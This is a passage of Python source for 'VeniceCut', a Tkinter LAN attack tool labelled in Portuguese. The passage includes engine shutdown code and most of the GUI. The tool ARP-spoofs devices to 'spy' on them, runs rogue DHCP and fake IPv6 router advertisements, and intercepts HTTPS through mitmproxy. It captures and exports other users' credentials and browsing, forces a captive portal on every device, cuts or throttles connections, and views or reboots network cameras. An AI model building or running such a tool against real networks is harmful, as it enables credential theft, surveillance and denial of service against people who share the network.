                            except Exception:
                                continue
                            if o.get("tipo") == "cred":
                                self._cred(o.get("ip", ""), o.get("tipo_cred", "proxy"),
                                           o.get("dado", ""))
                            else:
                                self._site(o.get("ip", ""), o.get("host", ""),
                                           o.get("url", ""), forcar=True)
                        pos = f.tell()
            except Exception:
                pass
            time.sleep(0.8)

    def stop_proxy(self):
        if self.proxy_proc:
            try:
                self.proxy_proc.terminate()
            except Exception:
                pass
            self.proxy_proc = None
        self.proxy_active = False
        self.add_log("proxy desligado")

    def export_har(self):
        entradas = []
        for ts, ip, host, url, ruido in list(self.site_log):
            if ruido:
                continue
            entradas.append({
                "startedDateTime": datetime.fromtimestamp(ts).isoformat() + "Z",
                "time": 0,
                "request": {"method": "GET", "url": url or f"https://{host}/",
                            "httpVersion": "HTTP/1.1", "headers": [],
                            "queryString": [], "cookies": [],
                            "headersSize": -1, "bodySize": 0},
                "response": {"status": 0, "statusText": "", "httpVersion": "HTTP/1.1",
                             "headers": [], "cookies": [],
                             "content": {"size": 0, "mimeType": "text/html"},
                             "redirectURL": "", "headersSize": -1, "bodySize": -1},
                "cache": {}, "timings": {"send": 0, "wait": 0, "receive": 0},
                "serverIPAddress": ip})
        with open(HAR, "w", encoding="utf-8") as f:
            json.dump({"log": {"version": "1.2",
                               "creator": {"name": "VeniceCut", "version": VERSAO},
                               "pages": [], "entries": entradas}}, f, indent=1)
        return len(entradas)

    def export_creds(self):
        with open(CREDS_CSV, "w", newline="", encoding="utf-8-sig") as f:
            w = csv.writer(f, delimiter=";")
            w.writerow(["hora", "ip", "mac", "tipo", "dado"])
            for ts, ip, mac, tipo, dado in self.cred_log:
                w.writerow([time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(ts)),
                            ip, mac, tipo, dado])
        return CREDS_CSV

    # ---- pcap
    def pcap_on(self):
        if self.pcap_writer:
            return
        self.pcap_writer = PcapWriter(PCAP, append=True, sync=True)
        self._garantir_sniffer()
        self.add_log(f"gravando {PCAP}")

    def pcap_off(self):
        if self.pcap_writer:
            try:
                self.pcap_writer.close()
            except Exception:
                pass
            self.pcap_writer = None
            self.add_log("gravacao encerrada")

    # ---- encerrar
    def shutdown(self):
        if getattr(self, "_shutdown_feito", False):
            return  # fechar() pela UI + atexit + signal podem chamar isto mais de uma vez
        self._shutdown_feito = True
        self.diag("shutdown iniciado", "fim")
        self.stop = True
        self.portal_desligar()
        self.sniff_on = False
        self.ra_ativo = False
        # RA com routerlifetime=0 pra qualquer aparelho que tenha aceitado
        # nossa rota falsa de IPv6 largar ela na hora - so zerar ra_ativo
        # (acima) parava de ANUNCIAR rota nova, mas quem ja tinha aceitado
        # ficava com a rota falsa ate ela expirar sozinha (ate 1800s/30min
        # - routerlifetime do RA em ra_ligar()), oferecida como se a rede
        # tivesse caido de verdade.
        try:
            self._ra_mata()
        except Exception:
            pass
        with self.lock:
            itens = list(self.devices.items())
            pend = list(self.bloqueados_fw)
            self.bloqueados_fw.clear()
        for ip, d in itens:
            try:
                self._restore(ip, self._mac_alvo(d), 2)
            except Exception:
                pass
        for ip in pend:
            self.fw_unblock(ip)
        self.shaper.parar()
        self.stop_proxy()
        self.pcap_off()
        for ip in list(self.cam_streams):
            self.fechar_stream(ip)
        # Igual o resto do shutdown (ARP restaurado, firewall liberado,
        # shaper parado): se fomos nos que ligamos o roteamento do Windows
        # pra usar "sistema", desligamos de novo ao sair - sempre, nao so
        # quando "nao cortado". Antes estava invertido (ligava o
        # roteamento do Windows se um bloqueio estivesse ativo no momento
        # de fechar, e so desligava se NAO estivesse), o que podia deixar
        # o PC roteando pacotes de verdade depois de fechar o programa.
        if self.modo_fwd == "sistema" and not self.hotspot:
            self._desliga_sistema()
        # Apaga o arquivo de estado por ultimo, de proposito: e o sinal
        # pro vc_watchdog.py de que o shutdown normal rodou e nao ha nada
        # pendente pra restaurar. Se o processo morrer ANTES de chegar
        # aqui (kill -9 no meio do shutdown), o arquivo continua existindo
        # com o ultimo estado gravado ha no maximo 2s e o watchdog
        # restaura do jeito que estava.
        try:
            os.remove(ESTADO_WATCHDOG)
        except Exception:
            pass
        self.diag_fechar()


class App(tk.Tk):
    def __init__(self, eng, cidr):
        super().__init__()
        self.e = eng
        self.cidr = cidr
        self.prev = {}
        self.sel_cam = None
        self.frames = {}
        self.tam_log = 0
        self.diag_lido = 0
        self._ficha_sig = None
        self._conns_vistas = set()
        self.escuro = bool(cfg_ler().get("escuro", False))
        self.title(f"VeniceCut {VERSAO}")
        self.geometry("1280x800")
        self.protocol("WM_DELETE_WINDOW", self.fechar)
        self._monta()
        self.after(700, self.refresh)

    def _monta(self):
        topo = ttk.Frame(self, padding=6)
        topo.pack(fill="x")
        ttk.Label(topo, text=f"VeniceCut {VERSAO}",
                  font=("Segoe UI", 12, "bold")).pack(side="left")
        ttk.Label(topo, text=f"  {self.e.iface_name}  {self.e.my_ip}  "
                             f"gw {self.e.gw_ip}  modo {self.e.modo_fwd}"
                             + ("  HOTSPOT" if self.e.hotspot else "")).pack(side="left")

        barra = ttk.Frame(self, padding=(6, 0, 6, 6))
        barra.pack(fill="x")

        def bt(txt, cmd):
            ttk.Button(barra, text=txt, command=cmd, width=14).pack(side="left", padx=2)

        bt("Selecionar todos", self.sel_all)
        bt("Escanear", self.scan)
        bt("Espiar", self.do_spy)
        bt("Despioar", self.do_despioar)
        bt("Limitar", self.do_limit)
        bt("Liberar limite", self.do_unlimit)
        bt("Bloquear", self.do_block)
        bt("Desbloquear", self.do_unblock)
        bt("Expulsar", self.do_kick)
        bt("KILL SWITCH", self.do_kill)
        bt("Restaurar", self.do_restore)
        bt("Modo forte", self.do_forte)
        bt("Escuro", self.do_tema)

        meio = ttk.Frame(self, padding=(6, 0, 6, 4))
        meio.pack(fill="both", expand=True)

        esq = ttk.Frame(meio)
        esq.pack(side="left", fill="both", expand=True)
        self.tree = ttk.Treeview(esq, columns=("ip", "mac", "fab", "mod", "host", "down",
                                               "up", "estado"),
                                 show="headings", selectmode="extended")
        for c, t, w in (("ip", "IP", 120), ("mac", "MAC", 140), ("fab", "Fabricante", 120),
                        ("mod", "Modelo", 150), ("host", "Host", 160), ("down", "↓", 70),
                        ("up", "↑", 70), ("estado", "Estado", 110)):
            self.tree.heading(c, text=t)
            self.tree.column(c, width=w, anchor="w")
        sb = ttk.Scrollbar(esq, orient="vertical", command=self.tree.yview)
        self.tree.configure(yscrollcommand=sb.set)
        self.tree.pack(side="left", fill="both", expand=True)
        sb.pack(side="left", fill="y")
        self.tree.bind("<<TreeviewSelect>>", lambda e: self.ficha())

        dir_ = ttk.Frame(meio, width=340)
        dir_.pack(side="right", fill="y", padx=(6, 0))
        dir_.pack_propagate(False)
        self.detalhe = tk.Text(dir_, width=42, relief="sunken", borderwidth=1,
                               font=("Consolas", 9), wrap="word")
        self.detalhe.pack(fill="both", expand=True)
        ttk.Button(dir_, text="Apelido", command=self.do_apelido).pack(fill="x", pady=1)
        ttk.Button(dir_, text="Identificar", command=self.do_finger).pack(fill="x", pady=1)
        ttk.Button(dir_, text="Exportar CSV", command=self.do_export).pack(fill="x", pady=1)
        ttk.Button(dir_, text="Relatorio HTML", command=self.do_relatorio).pack(fill="x", pady=1)
        ttk.Button(dir_, text="Gravar PCAP", command=self.do_pcap).pack(fill="x", pady=1)

        self.status = tk.StringVar(value="Ctrl+clique seleciona varios.")
        ttk.Label(self, textvariable=self.status, padding=4).pack(fill="x")

        abas = ttk.Notebook(self)
        abas.pack(fill="x", padx=6, pady=(2, 6))
        self.abas = abas

        nav = ttk.Frame(abas)
        topo_nav = ttk.Frame(nav, padding=3)
        topo_nav.pack(fill="x")
        self.ver_ruido = tk.BooleanVar(value=False)
        ttk.Checkbutton(topo_nav, text="mostrar ruido (anuncio, CDN, telemetria)",
                        variable=self.ver_ruido,
                        command=self._limpar_sites).pack(side="left")
        self.chk_dhcp = tk.BooleanVar(value=False)
        ttk.Checkbutton(topo_nav, text="DHCP falso", variable=self.chk_dhcp,
                        command=self.do_dhcp).pack(side="left", padx=8)
        self.chk_ra = tk.BooleanVar(value=False)
        ttk.Checkbutton(topo_nav, text="RA IPv6", variable=self.chk_ra,
                        command=self.do_ra).pack(side="left")
        ttk.Button(topo_nav, text="Limpar", command=self._limpar_sites).pack(side="right")
        self.sites = ttk.Treeview(nav, columns=("h", "ip", "ap", "site"),
                                  show="headings", height=7)
        for c, t, w in (("h", "Hora", 80), ("ip", "IP", 115), ("ap", "Aparelho", 180),
                        ("site", "Site", 520)):
            self.sites.heading(c, text=t)
            self.sites.column(c, width=w, anchor="w")
        self.sites.pack(fill="both", expand=True)
        abas.add(nav, text="Navegacao")

        cred = ttk.Frame(abas)
        linha_cred = ttk.Frame(cred, padding=3)
        linha_cred.pack(fill="x")
        ttk.Button(linha_cred, text="Exportar credenciais",
                   command=self.do_export_creds).pack(side="left")
        ttk.Button(linha_cred, text="Limpar",
                   command=self._limpar_creds).pack(side="left", padx=4)
        ttk.Label(linha_cred, text="HTTP direto e HTTPS pelo proxy").pack(side="left", padx=8)
        self.creds_tv = ttk.Treeview(cred, columns=("h", "ip", "tipo", "dado"),
                                     show="headings", height=7)
        for c, t, w in (("h", "Hora", 80), ("ip", "IP", 115), ("tipo", "Tipo", 150),
                        ("dado", "Capturado", 550)):
            self.creds_tv.heading(c, text=t)
            self.creds_tv.column(c, width=w, anchor="w")
        self.creds_tv.pack(fill="both", expand=True)
        abas.add(cred, text="Credenciais")

        cam = ttk.Frame(abas)
        linha_cam = ttk.Frame(cam, padding=3)
        linha_cam.pack(fill="x")
        ttk.Button(linha_cam, text="Procurar cameras",
                   command=self.do_procurar_cam).pack(side="left", padx=2)
        ttk.Button(linha_cam, text="Assistir", command=self.do_assistir).pack(side="left")
        ttk.Button(linha_cam, text="Parar", command=self.do_parar).pack(side="left", padx=2)
        ttk.Button(linha_cam, text="Reboot",
                   command=self.do_reboot_cam).pack(side="right", padx=2)
        self.cam_lista = tk.Listbox(cam, height=4)
        self.cam_lista.pack(fill="x", padx=3)
        self.mosaico = ttk.Frame(cam)
        self.mosaico.pack(fill="both", expand=True, padx=3, pady=3)
        abas.add(cam, text="Cameras")

        tvtab = ttk.Frame(abas)
        linha_tv = ttk.Frame(tvtab, padding=3)
        linha_tv.pack(fill="x")
        ttk.Button(linha_tv, text="Detectar TV/Cast (aparelho selecionado)",
                   command=self.do_tv_detectar).pack(side="left", padx=2)
        ttk.Button(linha_tv, text="Abrir YouTube na TV",
                   command=self.do_tv_youtube).pack(side="left", padx=2)
        self.lbl_tv = ttk.Label(
            tvtab, padding=4,
            text="Selecione um aparelho na aba de rede e clique em Detectar.",
            wraplength=640)
        self.lbl_tv.pack(fill="x", padx=3)
        remoto = ttk.LabelFrame(tvtab, text="Controle remoto (Roku)", padding=6)
        remoto.pack(padx=3, pady=3)
        linhas_remoto = (
            ("", "Cima", ""),
            ("Esquerda", "OK", "Direita"),
            ("", "Baixo", ""),
            ("Voltar", "Home", "Info"),
            ("Rev", "Play/Pausa", "Fwd"),
            ("Vol-", "Mudo", "Vol+"),
        )
        rotulo_tecla = {"Cima": "Up", "Baixo": "Down", "Esquerda": "Left",
                        "Direita": "Right", "OK": "Select", "Voltar": "Back",
                        "Home": "Home", "Info": "Info", "Rev": "Rev",
                        "Fwd": "Fwd", "Play/Pausa": "Play",
                        "Vol-": "VolumeDown", "Vol+": "VolumeUp",
                        "Mudo": "VolumeMute"}
        for r, linha in enumerate(linhas_remoto):
            for c, rotulo in enumerate(linha):
                if not rotulo:
                    continue
                tecla = rotulo_tecla[rotulo]
                ttk.Button(remoto, text=rotulo, width=10,
                          command=lambda t=tecla: self.do_tv_tecla(t)
                          ).grid(row=r, column=c, padx=2, pady=2)
        ttk.Label(tvtab, text="Apps instalados (so Roku lista; de 2 cliques "
                              "pra abrir):").pack(anchor="w", padx=3)
        self.apps_tv = tk.Listbox(tvtab, height=6)
        self.apps_tv.pack(fill="both", expand=True, padx=3, pady=(0, 4))
        self.apps_tv.bind("<Double-Button-1>", lambda e: self.do_tv_abrir_app())
        abas.add(tvtab, text="TV / Cast")

        dom = ttk.Frame(abas)
        linha_app = ttk.Frame(dom, padding=3)
        linha_app.pack(fill="x")
        ttk.Label(linha_app, text="Aplicativo:").pack(side="left")
        self.cb_app = ttk.Combobox(linha_app, values=sorted(APPS), width=14,
                                   state="readonly")
        self.cb_app.set("Instagram")
        self.cb_app.pack(side="left", padx=4)
        ttk.Button(linha_app, text="Bloquear app",
                   command=self.do_app_bloquear).pack(side="left")
        ttk.Button(linha_app, text="Liberar app",
                   command=self.do_app_liberar).pack(side="left", padx=4)
        ttk.Label(linha_app, text="(aparelho espiado; feche o app para valer)").pack(side="left")

        linha_dom = ttk.Frame(dom, padding=3)
        linha_dom.pack(fill="x")
        ttk.Label(linha_dom, text="Dominio:").pack(side="left")
        self.entrada = ttk.Entry(linha_dom, width=34)
        self.entrada.pack(side="left", padx=4)
        ttk.Button(linha_dom, text="Bloquear", command=self.do_black).pack(side="left")
        ttk.Button(linha_dom, text="Remover", command=self.do_black_del).pack(side="left", padx=4)
        self.dom_lista = tk.Listbox(dom, height=5)
        self.dom_lista.pack(fill="both", expand=True, padx=3, pady=3)
        abas.add(dom, text="Dominios e apps")

        portal = ttk.Frame(abas)
        lp = ttk.Frame(portal, padding=4)
        lp.pack(fill="x")
        ttk.Label(lp, text="URL:").pack(side="left")
        self.ent_portal = ttk.Entry(lp, width=52)
        self.ent_portal.pack(side="left", padx=4)
        ttk.Button(lp, text="Ligar portal", command=self.do_portal).pack(side="left", padx=2)
        ttk.Button(lp, text="Desligar", command=self.do_portal_off).pack(side="left")
        self.lbl_portal = ttk.Label(portal, padding=4, text=(
            "Ao ligar, TODO aparelho na rede (e quem entrar depois) cai "
            "sozinho nessa pagina - nao precisa selecionar nem clicar em "
            "Espiar."))
        self.lbl_portal.pack(fill="x")
        abas.add(portal, text="Portal")

        prox = ttk.Frame(abas)
        p1 = ttk.Frame(prox, padding=4)
        p1.pack(fill="x")
        self.proxy_btn = ttk.Button(p1, text="Ativar proxy", width=20,
                                    command=self.do_proxy)
        self.proxy_btn.pack(side="left", padx=2)
        ttk.Button(p1, text="Instalar mitmproxy",
                   command=self.do_instalar_mitm).pack(side="left", padx=2)
        ttk.Button(p1, text="Matar proxy preso",
                   command=self.do_matar_mitm).pack(side="left", padx=2)
        p2 = ttk.Frame(prox, padding=4)
        p2.pack(fill="x")
        ttk.Button(p2, text="Pasta do certificado",
                   command=self.do_cert).pack(side="left", padx=2)
        ttk.Button(p2, text="Exportar HAR", command=self.do_har).pack(side="left", padx=2)
        self.lbl_proxy = ttk.Label(prox, padding=4,
                                   text="Proxy parado. A porta e escolhida "
                                        "automaticamente a partir da 8080.")
        self.lbl_proxy.pack(fill="x")
        abas.add(prox, text="Proxy")

        diag = ttk.Frame(abas)
        linha_diag = ttk.Frame(diag, padding=3)
        linha_diag.pack(fill="x")
        self.diag_btn = ttk.Button(linha_diag, text="Trace ON", width=14,
                                   command=self.do_diag)
        self.diag_btn.pack(side="left", padx=2)
        ttk.Button(linha_diag, text="Copiar tudo",
                   command=self.do_diag_copiar).pack(side="left", padx=2)
        ttk.Button(linha_diag, text="Salvar",
                   command=self.do_diag_salvar).pack(side="left", padx=2)
        ttk.Button(linha_diag, text="Limpar",
                   command=self.do_diag_limpar).pack(side="left", padx=2)
        self.lbl_diag = ttk.Label(linha_diag, text="  trace completo ligado")
        self.lbl_diag.pack(side="left", padx=6)
        self.diagbox = tk.Text(diag, height=9, relief="sunken", borderwidth=1,
                               font=("Consolas", 8), wrap="none")
        self.diagbox.pack(fill="both", expand=True, padx=3, pady=3)
        abas.add(diag, text="Diagnostico")

        self.logbox = tk.Text(abas, height=6, relief="sunken", borderwidth=1,
                              font=("Consolas", 9))
        abas.add(self.logbox, text="Registro")

        self._tema()
        self.scan()

    # ---- tema
    def do_tema(self):
        self.escuro = not self.escuro
        cfg_gravar({"escuro": self.escuro})
        self._tema()

    def _tema(self):
        escuro = self.escuro
        s = ttk.Style(self)
        try:
            s.theme_use("clam")
        except Exception:
            pass
        if escuro:
            fundo, letra, campo = "#000000", "#00ff00", "#001400"
        else:
            fundo, letra, campo = "#f0f0f0", "#000000", "#ffffff"
        try:
            self.configure(bg=fundo)
        except Exception:
            pass
        for est in ("TFrame", "TLabelframe", "TLabel", "TCheckbutton",
                    "TRadiobutton", "TNotebook", "TMenubutton", "TLabelframe.Label"):
            s.configure(est, background=fundo, foreground=letra)
        s.configure("TButton", background=campo, foreground=letra)
        s.map("TButton", background=[("active", "#004400" if escuro else "#dcdcdc")],
              foreground=[("active", "#00ff00" if escuro else "#000000")])
        s.configure("TNotebook.Tab", background=fundo, foreground=letra)
        s.map("TNotebook.Tab", background=[("selected", campo)],
              foreground=[("selected", letra)])
        s.configure("Treeview", background=campo, fieldbackground=campo,
                    foreground=letra)
        s.map("Treeview", background=[("selected", "#005500" if escuro else "#4a6984")],
              foreground=[("selected", "#ffffff")])
        s.configure("Treeview.Heading", background=fundo, foreground=letra)
        s.configure("TEntry", fieldbackground=campo, foreground=letra)
        s.configure("TCombobox", fieldbackground=campo, foreground=letra)
        s.configure("TScrollbar", background=fundo, troughcolor=campo)
        for w in (self.detalhe, self.logbox, self.diagbox, self.cam_lista,
                  self.dom_lista):
            try:
                w.configure(bg=campo, fg=letra, insertbackground=letra,
                            selectbackground="#005500", selectforeground="#ffffff",
                            highlightbackground=fundo)
            except Exception:
                pass
        if escuro:
            self.tree.tag_configure("me", background="#004400", foreground="#00ff00")
            self.tree.tag_configure("gw", background="#002244", foreground="#00ddff")
            self.tree.tag_configure("spy", background="#003300", foreground="#00ff00")
            self.tree.tag_configure("limited", background="#333300", foreground="#ffff00")
            self.tree.tag_configure("blocked", background="#330000", foreground="#ff5555")
            self.tree.tag_configure("cut", background="#330000", foreground="#ff5555")
            self.tree.tag_configure("kicked", background="#332200", foreground="#ffaa00")
            self.sites.tag_configure("ruido", foreground="#009900")
        else:
            self.tree.tag_configure("me", background="#bdf0b8", foreground="#000000")
            self.tree.tag_configure("gw", background="#dce6f7", foreground="#000000")
            self.tree.tag_configure("spy", background="#d8f5d0", foreground="#000000")
            self.tree.tag_configure("limited", background="#fff3b0", foreground="#000000")
            self.tree.tag_configure("blocked", background="#ffd6d6", foreground="#000000")
            self.tree.tag_configure("cut", background="#ffd6d6", foreground="#000000")
            self.tree.tag_configure("kicked", background="#ffe0b0", foreground="#000000")
            self.sites.tag_configure("ruido", foreground="#808080")

    # ---- helpers
    def selecionados(self):
        # A linha da tabela agora e identificada pelo MAC (estavel mesmo se
        # o DHCP trocar o IP do aparelho), entao traduz cada MAC selecionado
        # para o IP atual antes de devolver - quem chama isto continua
        # recebendo IPs, como sempre.
        macs = [i for i in self.tree.selection()
                if i not in (self.e.my_mac, self.e.gw_mac)]
        if not macs:
            return []
        ips = []
        with self.e.lock:
            por_mac = {d.mac: d.ip for d in self.e.devices.values()}
        for mac in macs:
            ip = por_mac.get(mac)
            if ip:
                ips.append(ip)
        return ips

    def sel_all(self):
        self.tree.selection_set([i for i in self.tree.get_children()
                                 if i not in (self.e.my_mac, self.e.gw_mac)])

    def scan(self):
        threading.Thread(target=self.e.scan, args=(self.cidr,), daemon=True).start()

    def do_spy(self):
        alvos = self.selecionados()
        if not alvos:
            return messagebox.showinfo("VeniceCut", "Selecione um aparelho.")
        for ip in alvos:
            self.e.spy(ip)

    def do_despioar(self):
        alvos = self.selecionados()
        if not alvos:
            return messagebox.showinfo("VeniceCut", "Selecione um aparelho.")
        for ip in alvos:
            self.e.despioar(ip)

    def do_limit(self):
        ips = self.selecionados()
        if not ips:
            return messagebox.showinfo("VeniceCut", "Selecione um aparelho.")
        kb = simpledialog.askinteger("Limitar", f"Velocidade maxima para {len(ips)} "
                                                f"aparelho(s) em kbit/s:",
                                     initialvalue=1000, minvalue=32, maxvalue=200000)
        if kb:
            for ip in ips:
                self.e.limit(ip, kb)

    def do_unlimit(self):
        for ip in self.selecionados():
            self.e.unlimit(ip)

    def do_block(self):
        alvos = self.selecionados()
        if not alvos:
            return messagebox.showinfo("VeniceCut", "Selecione um aparelho.")
        for ip in alvos:
            self.e.block(ip)

    def do_unblock(self):
        alvos = self.selecionados()
        if not alvos:
            return messagebox.showinfo("VeniceCut", "Selecione um aparelho.")
        for ip in alvos:
            self.e.unblock(ip)

    def do_kick(self):
        alvos = self.selecionados()
        if not alvos:
            return messagebox.showinfo("VeniceCut", "Selecione um aparelho.")
        n = 0
        for ip in alvos:
            if self.e.kick(ip):
                n += 1
        if n:
            messagebox.showinfo("Expulsar", f"{n} aparelho(s) expulso(s) por 20 "
                                            f"segundos. Veja o Registro.")

    def do_restore(self):
        threading.Thread(target=self.e.restore_all, daemon=True).start()

    def do_kill(self):
        if messagebox.askyesno("KILL SWITCH", "Cortar a internet de TODOS os aparelhos?"):
            threading.Thread(target=self.e.block_all, daemon=True).start()

    def do_forte(self):
        self.e.modo_forte = not self.e.modo_forte
        self.e.add_log(f"modo forte {'ON' if self.e.modo_forte else 'OFF'}")
        for ip in list(self.e.bloqueados_fw):
            self.e.fw_forte(ip, self.e.modo_forte)

    def do_dhcp(self):
        self.e.dhcp_rogue = bool(self.chk_dhcp.get())
        self.e._garantir_sniffer()
        self.e.add_log(f"DHCP falso {'ON' if self.e.dhcp_rogue else 'OFF'}")

    def do_ra(self):
        self.e.ra_ligar(bool(self.chk_ra.get()))

    # ---- diagnostico
    def do_diag(self):
        self.e.diag_on = not self.e.diag_on
        if self.e.diag_on and not self.e.diag_fh:
            self.e.diag_abrir()
        self.diag_btn.config(text="Trace ON" if self.e.diag_on else "Trace OFF")
        self.lbl_diag.config(text="  trace completo ligado" if self.e.diag_on
                             else "  trace DESLIGADO")

    def do_diag_copiar(self):
        texto = self.diagbox.get("1.0", "end")
        self.clipboard_clear()
        self.clipboard_append(texto)
        self.lbl_diag.config(text="  copiado para a area de transferencia")

    def do_diag_salvar(self):
        caminho = filedialog.asksaveasfilename(defaultextension=".log",
                                               filetypes=[("Log", "*.log")])
        if not caminho:
            return
        with open(caminho, "w", encoding="utf-8") as f:
            f.write(self.diagbox.get("1.0", "end"))
        self.lbl_diag.config(text=f"  salvo em {caminho}")

    def do_diag_limpar(self):
        self.diagbox.delete("1.0", "end")
        self.diag_lido = len(self.e.diag_buf)

    def do_app_bloquear(self):
        nome = self.cb_app.get()
        if not nome:
            return
        self.e.bloquear_app(nome)
        if nome not in self.dom_lista.get(0, "end"):
            self.dom_lista.insert("end", f"[APP] {nome}")

    def do_app_liberar(self):
        nome = self.cb_app.get()
        if not nome:
            return
        self.e.liberar_app(nome)
        itens = self.dom_lista.get(0, "end")
        for i, txt in enumerate(itens):
            if txt == f"[APP] {nome}":
                self.dom_lista.delete(i)
                break

    def do_apelido(self):
        sel = self.tree.selection()
        if not sel:
            return
        mac = sel[0]
        with self.e.lock:
            d = next((x for x in self.e.devices.values() if x.mac == mac), None)
        if not d:
            return
        nome = simpledialog.askstring("Apelido", "Nome para este aparelho:",
                                      initialvalue=d.apelido, parent=self)
        if nome is not None:
            d.apelido = nome.strip()[:40]

    def do_finger(self):
        for ip in self.selecionados():
            d = self.e.devices.get(ip)
            if d:
                threading.Thread(target=self.e._finger, args=(d,), daemon=True).start()

    def do_pcap(self):
        if self.e.pcap_writer:
            self.e.pcap_off()
        else:
            self.e.pcap_on()

    def do_export(self):
        caminho = filedialog.asksaveasfilename(defaultextension=".csv",
                                               filetypes=[("CSV", "*.csv")])
        if not caminho:
            return
        with self.e.lock:
            dados = list(self.e.devices.values())
        with open(caminho, "w", newline="", encoding="utf-8-sig") as f:
            w = csv.writer(f, delimiter=";")
            w.writerow(["ip", "mac", "fabricante", "modelo", "host", "dhcp",
                        "apelido", "user_agent", "estado", "portas", "sites"])
            for d in dados:
                w.writerow([d.ip, d.mac, d.vendor, d.modelo, d.hostname, d.dhcp_name,
                            d.apelido, d.ua, d.state,
                            ",".join(str(p) for p in d.ports),
                            " | ".join(s for _, s, _, r in d.sites[-40:] if not r)])
        messagebox.showinfo("VeniceCut", f"Salvo em {caminho}")

    def do_relatorio(self):
        try:
            c = sqlite3.connect(DB, timeout=6)
            ev = c.execute("SELECT ts, ip, mac, tipo, detalhe FROM eventos "
                           "ORDER BY ts DESC LIMIT 2000").fetchall()
            st = c.execute("SELECT ts, ip, host, url FROM sites ORDER BY ts DESC "
                           "LIMIT 2000").fetchall()
            cr = c.execute("SELECT ts, ip, tipo, dado FROM creds ORDER BY ts DESC "
                           "LIMIT 1000").fetchall()
            c.close()
        except Exception as e:
            return messagebox.showerror("VeniceCut", str(e))

        def tab(rows, cols):
            out = "<table><tr>" + "".join(f"<th>{x}</th>" for x in cols) + "</tr>"
            for r in rows:
                out += "<tr>" + "".join(f"<td>{html.escape(str(x))}</td>" for x in r) + "</tr>"
            return out + "</table>"

        doc = ("<html><head><meta charset='utf-8'><title>VeniceCut</title>"
               "<style>body{font:12px Consolas,monospace}"
               "table{border-collapse:collapse;width:100%}"
               "td,th{border:1px solid #999;padding:3px 6px}th{background:#eee}"
               "</style></head><body><h1>Relatorio VeniceCut</h1>"
               f"<p>{datetime.now().isoformat(' ', 'seconds')}</p>")
        doc += "<h2>Eventos</h2>" + tab(ev, ("ts", "ip", "mac", "tipo", "detalhe"))
        doc += "<h2>Navegacao</h2>" + tab(st, ("ts", "ip", "host", "url"))
        doc += "<h2>Credenciais</h2>" + tab(cr, ("ts", "ip", "tipo", "dado"))
        doc += "</body></html>"
        with open(REPORT, "w", encoding="utf-8") as f:
            f.write(doc)
        webbrowser.open("file:///" + REPORT.replace("\\", "/"))

    def do_export_creds(self):
        caminho = self.e.export_creds()
        messagebox.showinfo("Credenciais", f"Salvo em {caminho}")

    def _limpar_creds(self):
        for i in self.creds_tv.get_children():
            self.creds_tv.delete(i)

    def do_black(self):
        alvo = self.e.black_add(self.entrada.get())
        if not alvo:
            return messagebox.showinfo("VeniceCut", "Digite um dominio valido, "
                                                    "ex: vagaspg.com.br")
        self.dom_lista.insert("end", alvo)
        self.entrada.delete(0, "end")

    def do_black_del(self):
        sel = self.dom_lista.curselection()
        if not sel:
            return
        item = self.dom_lista.get(sel[0])
        if item.startswith("[APP] "):
            self.e.liberar_app(item[6:])
        else:
            self.e.black_del(item)
        self.dom_lista.delete(sel[0])

    def do_procurar_cam(self):
        self.abas.select(2)
        self.e.add_log("procurando cameras (ONVIF, SSDP e RTSP na sub-rede)...")

        def trabalho():
            achados = self.e.descobrir_cameras(self.cidr)
            self.after(0, lambda: self._cams(achados))
        threading.Thread(target=trabalho, daemon=True).start()

    def _cams(self, achados):
        self.cam_lista.delete(0, "end")
        for ip, url in achados.items():
            self.cam_lista.insert("end", f"{ip}   {url}")
        self.e.add_log(f"cameras: {len(achados)}")

    def do_assistir(self):
        sel = self.cam_lista.curselection()
        if not sel:
            return messagebox.showinfo("Camera", "Selecione uma camera da lista.")
        ip = self.cam_lista.get(sel[0]).split()[0]
        self.sel_cam = ip
        if not PIL_OK:
            return messagebox.showinfo("Camera", "Instale pillow: python -m pip "
                                                 "install pillow")
        caixa = tk.Frame(self.mosaico, width=352, height=200, bg="#000")
        caixa.pack(side="left", padx=4, pady=4)
        caixa.pack_propagate(False)
        lbl = tk.Label(caixa, bg="#000", fg="#fff", text="conectando...")
        lbl.pack(fill="both", expand=True)
        self.frames[ip] = lbl

        def cb(img):
            # cb() e chamado direto da thread que le o ffmpeg (Engine.
            # abrir_stream) - Tkinter nao e thread-safe, PhotoImage() e
            # configure() mexendo em widget fora da thread principal da
            # GUI e receita pra travar ou derrubar o programa inteiro (as
            # vezes na hora, as vezes so depois de um tempo). Agenda no
            # loop principal com after() em vez de tocar o widget aqui.
            def aplicar():
                try:
                    foto = ImageTk.PhotoImage(img)
                    alvo = self.frames.get(ip)
                    if alvo:
                        alvo.configure(image=foto, text="")
                        alvo.image = foto
                except Exception:
                    pass
            self.after(0, aplicar)

        def abrir():
            if not self.e.abrir_stream(ip, cb):
                self.after(0, lambda: lbl.configure(text=f"falhou\n{ip}\nveja o Registro"))
        threading.Thread(target=abrir, daemon=True).start()

    def do_parar(self):
        if self.sel_cam:
            self.e.fechar_stream(self.sel_cam)
            lbl = self.frames.pop(self.sel_cam, None)
            if lbl:
                lbl.master.destroy()

    def do_reboot_cam(self):
        if self.sel_cam and not self.e.reboot_camera(self.sel_cam):
            messagebox.showinfo("Camera", "Reboot falhou.")

    def _tv_alvo(self):
        ips = self.selecionados()
        return ips[0] if ips else None

    def do_tv_detectar(self):
        ip = self._tv_alvo()
        if not ip:
            messagebox.showinfo("TV / Cast", "Selecione um aparelho na tabela.")
            return
        self.lbl_tv.config(text=f"Procurando TV/Cast em {ip}...")
        self.apps_tv.delete(0, "end")

        def trabalho(ip=ip):
            info = self.e.tv_detectar(ip)
            self.after(0, lambda: self._tv_mostrar(ip, info))

        threading.Thread(target=trabalho, daemon=True).start()

    def _tv_mostrar(self, ip, info):
        if not info:
            self.lbl_tv.config(
                text=f"Nada encontrado em {ip} (aparelho desligado, ou nao "
                     f"e Roku/DIAL/mDNS). Veja a aba Registro.")
            return
        self.lbl_tv.config(
            text=f"{ip}  |  nome: {info.get('nome') or '-'}  |  "
                 f"modelo: {info.get('modelo') or '-'}  |  "
                 f"protocolo: {info.get('tipo', '?')}")
        for app_id, nome in info.get("apps", []):
            self.apps_tv.insert("end", f"{app_id}   {nome}")

    def do_tv_tecla(self, tecla):
        ip = self._tv_alvo()
        if not ip:
            return
        threading.Thread(target=self.e.tv_tecla, args=(ip, tecla),
                         daemon=True).start()

    def do_tv_abrir_app(self):
        ip = self._tv_alvo()
        sel = self.apps_tv.curselection()
        if not ip or not sel:
            return
